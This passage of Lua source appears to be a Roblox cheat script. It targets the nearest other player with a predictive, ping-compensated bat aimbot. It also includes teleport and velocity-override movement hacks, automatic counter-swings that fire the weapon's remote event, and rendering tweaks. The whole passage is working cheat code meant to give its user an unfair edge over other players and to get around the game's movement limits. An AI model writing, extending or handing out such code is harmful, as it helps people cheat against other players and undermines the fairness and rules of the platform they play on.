            if (tgt-hrp.Position).Magnitude<1 then arPhase=2;local d=AP_R2-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end;return end
            local d=AP_R1-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end
        elseif arPhase==2 then
            local tgt=Vector3.new(AP_R2.X,hrp.Position.Y,AP_R2.Z)
            if (tgt-hrp.Position).Magnitude<1 then hum:Move(Vector3.zero,false);if not carrySpeedActive then hrp.Velocity=Vector3.zero end;autoRightEnabled=false;if arConn then arConn:Disconnect();arConn=nil end;arPhase=1;if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end;return end
            local d=AP_R2-hrp.Position;local mv=Vector3.new(d.X,0,d.Z).Unit;hum:Move(mv,false);if not carrySpeedActive then hrp.Velocity=Vector3.new(mv.X*spd,hrp.Velocity.Y,mv.Z*spd) end
        end
        if autoMoveSwingEnabled and not _arSwingDebounce then
            _arSwingDebounce=true
            local bat=findBat()
            if bat then
                if bat.Parent~=char then pcall(function() hum:EquipTool(bat) end) end
                pcall(function() bat:Activate() end)
            end
            task.delay(autoMoveSwingInterval,function() _arSwingDebounce=false end)
        end
    end)
end
end 


local _dropConn=nil
local _dropAutoTPPaused=false
local _dropSuppressGrabUntil=0

local function resumeAutoTPAfterDrop()
    if _dropAutoTPPaused then
        _dropAutoTPPaused=false
        if autoTPEnabled and startAutoTP then startAutoTP() end
    end
end

local function runAfterDropAction()
    local mode=afterDropActionMode
    if not afterDropActionEnabled or (mode~="Bat Aimbot" and mode~="Bat TP") then return end
    task.delay(.12,function()
        if dropActive or (_GACC.safeBlocked and _GACC.safeBlocked()) then return end
        local char=LP.Character
        local hum=char and char:FindFirstChildOfClass("Humanoid")
        if not hum or hum.Health<=0 then return end
        if mode=="Bat Aimbot" then
            if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
            if batDesyncTpEnabled and stopBatDesyncTp then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end end
            if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
            if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
            autoBatEnabled=true
            if startBatAimbot then startBatAimbot() end
            if autoBatSetVisual then autoBatSetVisual(true) end
            if mobBtnRefs.autoBat then mobBtnRefs.autoBat(true) end
        else
            if autoBatEnabled and stopBatAimbot then autoBatEnabled=false;stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
            if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
            if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
            if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
            batDesyncTpEnabled=true
            if startBatDesyncTp then startBatDesyncTp() end
            if batDesyncTpSetVisual then batDesyncTpSetVisual(true) end
            if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(true) end
        end
    end)
end

local function finishJumpDrop(suppressFor,triggerAfterDrop)
    dropActive=false
    _dropSuppressGrabUntil=tick()+(suppressFor or 0.45)
    if _dropConn then _dropConn:Disconnect();_dropConn=nil end
    resumeAutoTPAfterDrop()
    if triggerAfterDrop then runAfterDropAction() end
end

local function runJumpDrop()
    if dropActive then return end
    if autoBatEnabled then
        autoBatEnabled=false
        if stopBatAimbot then stopBatAimbot() end
        if autoBatSetVisual then autoBatSetVisual(false) end
        if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end
    end
    if aimbotV2Enabled and stopAimbotV2 then
        aimbotV2Enabled=false
        stopAimbotV2()
        if aimbotV2SetVisual then aimbotV2SetVisual(false) end
    end

    local char=LP.Character
    if not char then return end
    local root=char:FindFirstChild("HumanoidRootPart")
    if not root then return end
    local hum=char:FindFirstChildOfClass("Humanoid")

    -- Pause Auto TP without switching its saved toggle off.
    if autoTPEnabled then
        _dropAutoTPPaused=true
        if autoTPConn then
            pcall(task.cancel,autoTPConn)
            autoTPConn=nil
        end
    end

    dropActive=true
    _dropSuppressGrabUntil=tick()+1

    -- Stop walking and active movers so they cannot cancel the upward burst.
    pcall(function()
        if hum then
            hum:Move(Vector3.zero,false)
            hum.AutoRotate=true
        end
        for _,inst in ipairs(root:GetChildren()) do
            if inst:IsA("LinearVelocity") or inst:IsA("BodyVelocity") or inst:IsA("VectorForce") then
                pcall(function() inst.Enabled=false end)
                pcall(function() inst.Velocity=Vector3.zero end)
                pcall(function() inst.VectorVelocity=Vector3.zero end)
                pcall(function() inst.Force=Vector3.zero end)
            end
        end
    end)

    local t0=tick()
    if _dropConn then _dropConn:Disconnect();_dropConn=nil end

    -- RenderStepped runs after the normal/carry Heartbeat mover, matching 7 Up.
    _dropConn=RunService.RenderStepped:Connect(function()
        local currentChar=LP.Character
        local r=currentChar and currentChar:FindFirstChild("HumanoidRootPart")
        if not r or not dropActive then
            finishJumpDrop(0.45)
            return
        end

        pcall(function()
            for _,inst in ipairs(r:GetChildren()) do
                if inst:IsA("LinearVelocity") then
                    inst.Enabled=false
                    inst.PlaneVelocity=Vector2.zero
                    inst.VectorVelocity=Vector3.zero
                end
            end
        end)

        if tick()-t0>=DROP_ASCEND_DURATION then
            pcall(function()
                local rp=RaycastParams.new()
                rp.FilterDescendantsInstances={currentChar}
                rp.FilterType=Enum.RaycastFilterType.Exclude
                local rr=workspace:Raycast(r.Position,Vector3.new(0,-2000,0),rp)
                if rr then
                    local hum2=currentChar:FindFirstChildOfClass("Humanoid")
                    local off=((hum2 and hum2.HipHeight) or 2)+(r.Size.Y/2)
                    r.CFrame=CFrame.new(r.Position.X,rr.Position.Y+off,r.Position.Z)
                    r.AssemblyLinearVelocity=Vector3.zero
                    r.AssemblyAngularVelocity=Vector3.zero
                    r.Velocity=Vector3.zero
                end
            end)
            finishJumpDrop(0.6,true)
            return
        end

        r.AssemblyLinearVelocity=Vector3.new(0,DROP_ASCEND_SPEED,0)
        r.AssemblyAngularVelocity=Vector3.zero
        r.Velocity=Vector3.new(0,DROP_ASCEND_SPEED,0)
    end)
end

runDrop=function()
    runJumpDrop()
end

LP.CharacterRemoving:Connect(function()
    finishJumpDrop(0.45,false)
end)

do 
local function doAutoTPDown(force)
    local char=LP.Character;if not char then return end;local hrp=char:FindFirstChild("HumanoidRootPart");if not hrp then return end
    local hum2=char:FindFirstChildOfClass("Humanoid");if not hum2 then return end
    if not force then if hum2.FloorMaterial~=Enum.Material.Air then return end;if not(hrp.Position.Y>=autoTPHeight) then return end end
    hrp.CFrame=CFrame.new(hrp.Position.X,-7.00,hrp.Position.Z)*CFrame.Angles(0,select(2,hrp.CFrame:ToEulerAnglesYXZ()),0);hrp.Velocity=Vector3.zero
end

startAutoTP=function()
    if autoTPConn then task.cancel(autoTPConn);autoTPConn=nil end
    autoTPConn=task.spawn(function() while autoTPEnabled do task.wait(0.1);pcall(function() doAutoTPDown(false) end) end end)
end

stopAutoTP=function() autoTPEnabled=false;if autoTPConn then task.cancel(autoTPConn);autoTPConn=nil end end
runTPFloor=function() pcall(function() doAutoTPDown(true) end) end
end 

do 
local STRETCH_NAME="Movee_Stretch"
enableStretchRez=function()
    stretchRezEnabled=true;if stretchRezConn then stretchRezConn:Disconnect() end
    pcall(function() RunService:UnbindFromRenderStep(STRETCH_NAME) end)
    pcall(function() RunService:BindToRenderStep(STRETCH_NAME,Enum.RenderPriority.Last.Value-1,function() local cam=workspace.CurrentCamera;if cam then cam.CFrame=cam.CFrame*CFrame.new(0,0,0,1,0,0,0,0.8,0,0,0,1) end end) end)
end

disableStretchRez=function() stretchRezEnabled=false;pcall(function() RunService:UnbindFromRenderStep(STRETCH_NAME) end) end

local defLightBrightness,defLightClock,defLightAmbient
local function applyAntiLagDerender(obj)
    pcall(function()
        if obj:IsA("Accessory") or obj:IsA("Hat") then obj:Destroy()
        elseif obj:IsA("BasePart") then obj.Material=Enum.Material.Plastic;obj.Reflectance=0;obj.CastShadow=false
        elseif obj:IsA("Decal") or obj:IsA("Texture") then obj.Transparency=1
        elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam") or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles") then obj.Enabled=false end
    end)
end

enableAntiLag=function()
    removeAccessoriesEnabled=true;antiLagEnabled=true
    defLightBrightness=defLightBrightness or Lighting.Brightness;defLightClock=defLightClock or Lighting.ClockTime;defLightAmbient=defLightAmbient or Lighting.OutdoorAmbient
    Lighting.GlobalShadows=false;Lighting.FogEnd=1e10;Lighting.Brightness=1;Lighting.EnvironmentDiffuseScale=0;Lighting.EnvironmentSpecularScale=0
    for _,e in pairs(Lighting:GetChildren()) do pcall(function() if e:IsA("BlurEffect") or e:IsA("SunRaysEffect") or e:IsA("ColorCorrectionEffect") or e:IsA("BloomEffect") or e:IsA("DepthOfFieldEffect") then e.Enabled=false end end) end
    for _,obj in ipairs(workspace:GetDescendants()) do applyAntiLagDerender(obj) end
    if antiLagDescConn then antiLagDescConn:Disconnect() end
    antiLagDescConn=workspace.DescendantAdded:Connect(function(obj) if removeAccessoriesEnabled then applyAntiLagDerender(obj) end end)
end

disableAntiLag=function()
    removeAccessoriesEnabled=false;antiLagEnabled=false;if antiLagDescConn then antiLagDescConn:Disconnect();antiLagDescConn=nil end
    pcall(function() if defLightBrightness then Lighting.Brightness=defLightBrightness end;if defLightClock then Lighting.ClockTime=defLightClock end;if defLightAmbient then Lighting.OutdoorAmbient=defLightAmbient end;Lighting.ExposureCompensation=0 end)
end
end 

do 
local function findMedusa()
    local c=LP.Character;if not c then return nil end
    for _,t in ipairs(c:GetChildren()) do if t:IsA("Tool") then local n=t.Name:lower();if n:find("medusa") or n:find("head") or n:find("stone") then return t end end end
    local bp=LP:FindFirstChild("Backpack");if bp then for _,t in ipairs(bp:GetChildren()) do if t:IsA("Tool") then local n=t.Name:lower();if n:find("medusa") or n:find("head") or n:find("stone") then return t end end end end
    return nil
end

local function useMedusaCounter()
    if medusaDebounce then return end;if MEDUSA_COOLDOWN>(tick()-medusaLastUsed) then return end
    local c=LP.Character;if not c then return end;medusaDebounce=true
    local med=findMedusa();if not med then medusaDebounce=false;return end
    if med.Parent~=c then local hum2=c:FindFirstChildOfClass("Humanoid");if hum2 then hum2:EquipTool(med) end end
    pcall(function() med:Activate() end);medusaLastUsed=tick();medusaDebounce=false
end

local function onAnchorChanged(part)
    return part:GetPropertyChangedSignal("Anchored"):Connect(function()
        if part.Anchored and part.Transparency==1 then
            if medusaCounterEnabled then useMedusaCounter() end
        end
    end)
end

setupMedusa=function(char)
    for _,c in pairs(Conns.anchor) do pcall(function() c:Disconnect() end) end;Conns.anchor={}
    if not char then return end
    for _,part in ipairs(char:GetDescendants()) do if part:IsA("BasePart") then table.insert(Conns.anchor,onAnchorChanged(part)) end end
    table.insert(Conns.anchor,char.DescendantAdded:Connect(function(part) if part:IsA("BasePart") then table.insert(Conns.anchor,onAnchorChanged(part)) end end))
end

stopMedusaCounter=function() for _,c in pairs(Conns.anchor) do pcall(function() c:Disconnect() end) end;Conns.anchor={} end
end 

do 
local BAT_COUNTER_SLAP_LIST={"Bat","Slap","Iron Slap","Gold Slap","Diamond Slap","Emerald Slap","Ruby Slap","Dark Matter Slap","Flame Slap","Nuclear Slap","Galaxy Slap","Glitched Slap"}

local function findBatForCounter()
    local c=LP.Character;if not c then return nil end;local bp=LP:FindFirstChildOfClass("Backpack")
    for _,name in ipairs(BAT_COUNTER_SLAP_LIST) do local t=c:FindFirstChild(name) or (bp and bp:FindFirstChild(name));if t then return t end end
    for _,ch in ipairs(c:GetChildren()) do if ch:IsA("Tool") and ch.Name:lower():find("bat") then return ch end end
    if bp then for _,ch in ipairs(bp:GetChildren()) do if ch:IsA("Tool") and ch.Name:lower():find("bat") then return ch end end end
    return nil
end

local function swingBatForCounter(bat,char)
    local hum2=char:FindFirstChildOfClass("Humanoid")
    if bat.Parent~=char then if hum2 then pcall(function() hum2:EquipTool(bat) end) end;task.wait(0.05) end
    local remote=bat:FindFirstChildOfClass("RemoteEvent") or bat:FindFirstChildOfClass("RemoteFunction")
    if remote and remote:IsA("RemoteEvent") then pcall(function() remote:FireServer() end);task.wait(0.15);pcall(function() remote:FireServer() end)
    else pcall(function() bat:Activate() end);task.wait(0.15);pcall(function() bat:Activate() end) end
end

startBatCounter=function()
    if Conns.batCounter then return end
    Conns.batCounter=RunService.Heartbeat:Connect(function()
        if not batCounterEnabled or batCounterDebounce then return end
        local char=LP.Character;if not char then return end;local hum2=char:FindFirstChildOfClass("Humanoid");if not hum2 then return end
        local st=hum2:GetState()
        if st==Enum.HumanoidStateType.Physics or st==Enum.HumanoidStateType.Ragdoll or st==Enum.HumanoidStateType.FallingDown then
            batCounterDebounce=true;task.spawn(function() local bat=findBatForCounter();if bat then swingBatForCounter(bat,char) end;task.wait(0.5);batCounterDebounce=false end)
        end
    end)
end

stopBatCounter=function() if Conns.batCounter then Conns.batCounter:Disconnect();Conns.batCounter=nil end;batCounterDebounce=false end
end 


;(function() 
local CONFIG = {
    FollowSpeed = 55, MaxSpeed = 59, ActivateDistance = 13, MinFollowDistance = 1,
    PredictionTime = 0.22, PredictAhead = 3, JumpSpeedBoost = 1.5, ActivationDelay = 0.2,
    ServerTickrate = 1/60, PingSampleSize = 10, MinPingComp = 0.03, MaxPingComp = 0.25,
    VelocityHistorySize = 8, AccelHistorySize = 4, AerialHistorySize = 6, VerticalHistorySize = 5,
    VelocitySmoothing = 0.2, AerialSmoothing = 0.15, MaxVelocityChange = 150, MaxHorizontalVel = 80,
    AccelerationWeight = 0.3, Gravity = 196.2, AirControlFactor = 0.8, AerialVelocityDecay = 0.95,
    AerialDirectionWeight = 0.6, MinAirborneTime = 0.08,
}

local State = {
    TargetPlayer = nil, LastTargetPos = nil, TargetVelocity = Vector3.zero, SmoothedVelocity = Vector3.zero,
    VelocityHistory = {}, AirborneTime = 0, LastActivationTime = 0, HighYVelocityTime = 0,
    PingHistory = {}, CurrentPing = 0.1, AccelerationHistory = {}, LastDirectionChangeTime = 0,
    PreviousDirection = nil, WasAirborne = false, AerialVelocityHistory = {}, AerialSmoothVelocity = Vector3.zero,
    LastGroundedPosition = nil, LastYVelocity = 0, PeakHeight = 0, GroundHeight = 0,
    LastJumpTime = 0, IsMultiJumping = false, VerticalVelocityHistory = {}, RealPingMs = 0,
}

task.spawn(function()
    while true do
        pcall(function()
            local ok, val = pcall(function() return LP.Ping end)
            if ok and type(val) == "number" and val > 0 then State.RealPingMs = val; return end
            local stats = game:GetService("Stats")
            local ok2, val2 = pcall(function() return stats.Network.ServerStatsItem["Data Ping"]:GetValue() end)
            if ok2 and type(val2) == "number" then State.RealPingMs = math.floor(val2) end
        end)
        task.wait(0.5)
    end
end)

local function updatePing()
    local pingSeconds = State.RealPingMs / 1000
    table.insert(State.PingHistory, pingSeconds)
    if #State.PingHistory > CONFIG.PingSampleSize then table.remove(State.PingHistory, 1) end
    local sum = 0
    for _, p in ipairs(State.PingHistory) do sum = sum + p end
    State.CurrentPing = sum / #State.PingHistory
    State.CurrentPing = math.clamp(State.CurrentPing, CONFIG.MinPingComp, CONFIG.MaxPingComp)
end

task.spawn(function() while true do task.wait(0.5);pcall(updatePing) end end)

local function getNearestPlayer()
    local char = LP.Character; if not char then return nil end
    local root = char:FindFirstChild("HumanoidRootPart"); if not root then return nil end
    local myPos = root.Position; local nearestDist = math.huge; local nearestPlayer = nil
    for _, p in ipairs(Players:GetPlayers()) do
        if p ~= LP and p.Character then
            local otherRoot = p.Character:FindFirstChild("HumanoidRootPart")
            if otherRoot then
                local dist = (myPos - otherRoot.Position).Magnitude
                if dist < nearestDist then nearestDist = dist; nearestPlayer = p end
            end
        end
    end
    return nearestPlayer
end

local function getAverageVelocity()
    if #State.VelocityHistory == 0 then return Vector3.zero end
    local sum = Vector3.zero
    for _, vel in ipairs(State.VelocityHistory) do sum = sum + vel end
    return sum / #State.VelocityHistory
end

local function getAverageAcceleration()
    if #State.AccelerationHistory == 0 then return Vector3.zero end
    local sum = Vector3.zero
    for _, a in ipairs(State.AccelerationHistory) do sum = sum + a end
    return sum / #State.AccelerationHistory
end

local function getAverageAerialVelocity()
    if #State.AerialVelocityHistory == 0 then return Vector3.zero end
    local sum = Vector3.zero
    for _, vel in ipairs(State.AerialVelocityHistory) do sum = sum + Vector3.new(vel.X, 0, vel.Z) end
    return sum / #State.AerialVelocityHistory
end

local function getAverageVerticalVelocity()
    if #State.VerticalVelocityHistory == 0 then return 0 end
    local sum = 0
    for _, y in ipairs(State.VerticalVelocityHistory) do sum = sum + y end
    return sum / #State.VerticalVelocityHistory
end

local function detectMultiJump(currentYVel, wasRising)
    local t = tick()
    if State.LastYVelocity < -5 and currentYVel > 10 then
        if t - State.LastJumpTime < 0.2 then return true end
        State.LastJumpTime = t; return true
    end
    return false
end

local function isFallingFromHeight(currentPos, yVel) return (currentPos.Y - State.GroundHeight > 20) and yVel < -15 end

local function isAerialStrafing()
    if #State.AerialVelocityHistory < 3 then return false end
    local dc = 0
    for i = 2, #State.AerialVelocityHistory do
        local v1 = Vector3.new(State.AerialVelocityHistory[i-1].X, 0, State.AerialVelocityHistory[i-1].Z)
        local v2 = Vector3.new(State.AerialVelocityHistory[i].X, 0, State.AerialVelocityHistory[i].Z)
        if v1.Magnitude > 3 and v2.Magnitude > 3 then
            if v1.Unit:Dot(v2.Unit) < 0.7 then dc = dc + 1 end
        end
    end
    return dc >= 2
end

local function detectDirectionChange(currentVel)
    local horizontal = Vector3.new(currentVel.X, 0, currentVel.Z)
    if horizontal.Magnitude < 5 then return false end
    if State.PreviousDirection then
        local dot = State.PreviousDirection:Dot(horizontal.Unit)
        if dot < 0.5 then
            local t = tick()
            if t - State.LastDirectionChangeTime < 0.12 then
                State.PreviousDirection = horizontal.Unit; State.LastDirectionChangeTime = t; return true
            end
            State.LastDirectionChangeTime = t
        end
    end
    State.PreviousDirection = horizontal.Unit
    return false
end

local function isErraticMovement()
    if #State.VelocityHistory < 3 then return false end
    local changes = 0
    for i = 2, #State.VelocityHistory do
        local v1 = Vector3.new(State.VelocityHistory[i-1].X, 0, State.VelocityHistory[i-1].Z)
        local v2 = Vector3.new(State.VelocityHistory[i].X, 0, State.VelocityHistory[i].Z)
        if v1.Magnitude > 5 and v2.Magnitude > 5 then
            if v1.Unit:Dot(v2.Unit) < 0.3 then changes = changes + 1 end
        end
    end
    return changes >= 3
end

local function isInfiniteJumping()
    if #State.VelocityHistory < 3 then return false end
    local yc = 0
    for i = 2, #State.VelocityHistory do
        if math.abs(State.VelocityHistory[i].Y - State.VelocityHistory[i-1].Y) > 15 then yc = yc + 1 end
    end
    return yc >= 2
end

local function isJumpBoostCheat() return math.abs(State.TargetVelocity.Y) > 35 and State.HighYVelocityTime > 0.15 end
local function isExtremeJumpBoost() return math.abs(State.TargetVelocity.Y) > 50 end
local function isFloating() return State.AirborneTime > 0.15 and math.abs(State.TargetVelocity.Y) > 3 end

local function checkAirborne(targetRoot, targetPlayer)
    local params = RaycastParams.new()
    params.FilterType = Enum.RaycastFilterType.Exclude
    params.FilterDescendantsInstances = {targetPlayer.Character, LP.Character}
    local rayResult = workspace:Raycast(targetRoot.Position, Vector3.new(0, -100, 0), params)
    if rayResult then State.GroundHeight = rayResult.Position.Y; return false end
    return true
end

local function clampVelocityChange(newVel, oldVel, maxChange)
    local delta = newVel - oldVel
    if delta.Magnitude > maxChange then return oldVel + (delta.Unit * maxChange) end
    return newVel
end

local function smoothVelocity(current, target, alpha) return current:Lerp(target, alpha) end

local function predictAerialPosition(currentPos, velocity, dt, isStrafing, isFastFalling, isMultiJump)
    local horizVel = Vector3.new(velocity.X, 0, velocity.Z)
    local vertVel = velocity.Y
    if isStrafing then
        local avgAerial = getAverageAerialVelocity()
        horizVel = Vector3.new(avgAerial.X, 0, avgAerial.Z) * CONFIG.AirControlFactor
    else
        horizVel = horizVel * CONFIG.AirControlFactor
    end
    horizVel = horizVel * CONFIG.AerialVelocityDecay
    local gravityEffect = CONFIG.Gravity
    if isMultiJump then gravityEffect = gravityEffect * 0.3; vertVel = vertVel * 0.9 end
    local verticalDisplacement
    if isFastFalling then
        verticalDisplacement = (vertVel * dt) - (0.5 * gravityEffect * 1.2 * dt * dt) - (3.5 * dt)
    else
        verticalDisplacement = (vertVel * dt) - (0.5 * gravityEffect * dt * dt)
    end
    if vertVel > 8 and not isMultiJump then verticalDisplacement = verticalDisplacement + (2.5 * dt) end
    return currentPos + horizVel * dt + Vector3.new(0, verticalDisplacement, 0)
end

local function predictServerPosition(currentPos, velocity, acceleration, ping, isQuickTurn, isAerial, isStrafing, isFastFalling, isMultiJump)
    local serverDelay = ping + CONFIG.ServerTickrate
    if isQuickTurn then serverDelay = serverDelay * 1.5 end
    if isAerial then return predictAerialPosition(currentPos, velocity, serverDelay, isStrafing, isFastFalling, isMultiJump) end
    local predictedPos = currentPos + velocity * serverDelay
    if acceleration.Magnitude > 1 then predictedPos = predictedPos + (acceleration * CONFIG.AccelerationWeight) * (serverDelay * serverDelay * 0.5) end
    return predictedPos
end

local function updateRotationAngular(lookDirection, rootPart)
    if not rootPart then return end
    if lookDirection.Magnitude < 0.01 then return end
    local currentLook = rootPart.CFrame.LookVector
    local targetDir = lookDirection.Unit
    local axis = currentLook:Cross(targetDir)
    local angle = math.asin(math.clamp(axis.Magnitude, -1, 1))
    if axis.Magnitude > 0.01 then
        rootPart.AssemblyAngularVelocity = axis.Unit * angle * 80
    else
        rootPart.AssemblyAngularVelocity = Vector3.zero
    end
end

local rootPart = nil
local humanoid = nil

local function updateTargetInfo(dt)
    State.TargetPlayer = getNearestPlayer()
    if not State.TargetPlayer or not State.TargetPlayer.Character then
        State.TargetPlayer = nil; State.LastTargetPos = nil; State.TargetVelocity = Vector3.zero
        State.SmoothedVelocity = Vector3.zero; State.VelocityHistory = {}; State.AccelerationHistory = {}
        State.AerialVelocityHistory = {}; State.VerticalVelocityHistory = {}; State.AerialSmoothVelocity = Vector3.zero
        State.AirborneTime = 0; State.HighYVelocityTime = 0; State.PreviousDirection = nil
        State.WasAirborne = false; State.LastYVelocity = 0; State.PeakHeight = 0; State.IsMultiJumping = false
        return nil
    end
    local targetRoot = State.TargetPlayer.Character:FindFirstChild("HumanoidRootPart")
    if not targetRoot then return nil end
    local targetPos = targetRoot.Position
    if State.LastTargetPos then
        local deltaPos = targetPos - State.LastTargetPos
        local rawVelocity = deltaPos / dt
        rawVelocity = clampVelocityChange(rawVelocity, State.TargetVelocity, CONFIG.MaxVelocityChange)
        local horizontalVel = Vector3.new(rawVelocity.X, 0, rawVelocity.Z)
        if horizontalVel.Magnitude > CONFIG.MaxHorizontalVel then
            horizontalVel = horizontalVel.Unit * CONFIG.MaxHorizontalVel
            rawVelocity = Vector3.new(horizontalVel.X, rawVelocity.Y, horizontalVel.Z)
        end
        local currentAcceleration = (rawVelocity - State.TargetVelocity) / dt
        table.insert(State.AccelerationHistory, currentAcceleration)
        if #State.AccelerationHistory > CONFIG.AccelHistorySize then table.remove(State.AccelerationHistory, 1) end
        table.insert(State.VerticalVelocityHistory, rawVelocity.Y)
        if #State.VerticalVelocityHistory > CONFIG.VerticalHistorySize then table.remove(State.VerticalVelocityHistory, 1) end
        State.TargetVelocity = rawVelocity
        State.SmoothedVelocity = smoothVelocity(State.SmoothedVelocity, State.TargetVelocity, CONFIG.VelocitySmoothing)
        table.insert(State.VelocityHistory, State.TargetVelocity)
        if #State.VelocityHistory > CONFIG.VelocityHistorySize then table.remove(State.VelocityHistory, 1) end
    end
    State.LastTargetPos = targetPos
    if math.abs(State.TargetVelocity.Y) > 35 then State.HighYVelocityTime = State.HighYVelocityTime + dt
    else State.HighYVelocityTime = 0 end
    local isAirborne = checkAirborne(targetRoot, State.TargetPlayer)
    if isAirborne then
        State.AirborneTime = State.AirborneTime + dt
        if targetPos.Y > State.PeakHeight then State.PeakHeight = targetPos.Y end
        if State.AirborneTime >= CONFIG.MinAirborneTime then
            table.insert(State.AerialVelocityHistory, State.TargetVelocity)
            if #State.AerialVelocityHistory > CONFIG.AerialHistorySize then table.remove(State.AerialVelocityHistory, 1) end
            State.AerialSmoothVelocity = smoothVelocity(State.AerialSmoothVelocity, State.TargetVelocity, CONFIG.AerialSmoothing)
        end
        State.WasAirborne = true
    else
        State.AirborneTime = 0; State.WasAirborne = false; State.AerialVelocityHistory = {}
        State.AerialSmoothVelocity = Vector3.zero; State.LastGroundedPosition = targetPos; State.PeakHeight = 0
    end
    return targetRoot
end

local function computePrediction(targetRoot, dt)
    local targetPos = targetRoot.Position; local myPos = rootPart.Position
    local isJumping = math.abs(State.TargetVelocity.Y) > 8
    local isInfJump = isInfiniteJumping()
    local isFloater = isFloating()
    local isJumpBoost = isJumpBoostCheat()
    local isExtremeBoost = isExtremeJumpBoost()
    local isErratic = isErraticMovement()
    local avgVelocity = getAverageVelocity()
    local avgAcceleration = getAverageAcceleration()
    local isQuickTurn = detectDirectionChange(State.TargetVelocity)
    local isStrafing = isAerialStrafing()
    local isTrulyAirborne = (State.AirborneTime >= CONFIG.MinAirborneTime)
    local wasRising = State.LastYVelocity > 8
    State.IsMultiJumping = detectMultiJump(State.TargetVelocity.Y, wasRising)
    local isFastFalling = isFallingFromHeight(targetPos, State.TargetVelocity.Y)
    local avgYVel = getAverageVerticalVelocity()
    State.LastYVelocity = State.TargetVelocity.Y
    local predictionVel = State.TargetVelocity
    local predictionAccel = avgAcceleration
    local useCurrentPos = false
    if isExtremeBoost then
        useCurrentPos = true
        predictionVel = Vector3.new(avgVelocity.X, 0, avgVelocity.Z)
        predictionAccel = Vector3.zero
    elseif isJumpBoost then
        local avgH = Vector3.new(avgVelocity.X, 0, avgVelocity.Z)
        predictionVel = Vector3.new(avgH.X, State.TargetVelocity.Y * 0.15, avgH.Z)
        predictionAccel = Vector3.new(avgAcceleration.X, 0, avgAcceleration.Z)
    elseif isInfJump or isFloater then
        local avgH = Vector3.new(avgVelocity.X, 0, avgVelocity.Z)
        predictionVel = Vector3.new(avgH.X, State.TargetVelocity.Y * 0.5, avgH.Z)
        predictionAccel = Vector3.new(avgAcceleration.X * 0.5, 0, avgAcceleration.Z * 0.5)
    elseif isTrulyAirborne and isStrafing then
        local avgAerial = getAverageAerialVelocity()
        predictionVel = Vector3.new(
            State.AerialSmoothVelocity.X * CONFIG.AerialDirectionWeight + avgAerial.X * (1 - CONFIG.AerialDirectionWeight),
            avgYVel,
            State.AerialSmoothVelocity.Z * CONFIG.AerialDirectionWeight + avgAerial.Z * (1 - CONFIG.AerialDirectionWeight)
        )
        predictionAccel = Vector3.new(avgAcceleration.X * 0.3, 0, avgAcceleration.Z * 0.3)
    elseif isTrulyAirborne then
        predictionVel = Vector3.new(State.AerialSmoothVelocity.X, avgYVel, State.AerialSmoothVelocity.Z)
        predictionAccel = Vector3.zero
    elseif isErratic then
        predictionVel = Vector3.new(State.SmoothedVelocity.X, State.TargetVelocity.Y, State.SmoothedVelocity.Z)
        predictionAccel = Vector3.new(avgAcceleration.X * 0.7, 0, avgAcceleration.Z * 0.7)
    end
    local serverPredictedPos
    if useCurrentPos then serverPredictedPos = targetPos
    else
        serverPredictedPos = predictServerPosition(
            targetPos, predictionVel, predictionAccel, State.CurrentPing,
            isQuickTurn, isTrulyAirborne, isStrafing, isFastFalling, State.IsMultiJumping
        )
    end
    local predTime = CONFIG.PredictionTime * 1.1
    if isErratic then predTime = predTime * 0.6
    elseif isQuickTurn then predTime = predTime * 1.2
    elseif isTrulyAirborne and isStrafing then predTime = predTime * 0.7
    elseif isTrulyAirborne and isFastFalling then predTime = predTime * 1.3
    elseif isTrulyAirborne then predTime = predTime * 0.85 end
    local predictedPos
    if isTrulyAirborne then
        predictedPos = predictAerialPosition(serverPredictedPos, predictionVel, predTime, isStrafing, isFastFalling, State.IsMultiJumping)
    else
        predictedPos = serverPredictedPos + predictionVel * predTime
    end
    local verticalOffset = Vector3.zero
    if not isTrulyAirborne and not isExtremeBoost and not isJumpBoost and not isInfJump then
        if State.TargetVelocity.Y < -8 or State.TargetVelocity.Y > 8 then verticalOffset = Vector3.new(0, State.TargetVelocity.Y * 0.15, 0) end
    end
    predictedPos = predictedPos + verticalOffset
    local interceptOffset = Vector3.zero
    local horizontalVel = Vector3.new(predictionVel.X, 0, predictionVel.Z)
    if horizontalVel.Magnitude > 1 and not useCurrentPos then interceptOffset = horizontalVel.Unit * CONFIG.PredictAhead end
    local interceptPoint = predictedPos + interceptOffset
    return interceptPoint, targetPos, myPos, isJumping, isExtremeBoost, isJumpBoost, isInfJump, isFloater,
           isErratic, isQuickTurn, isTrulyAirborne, isStrafing, isFastFalling
end

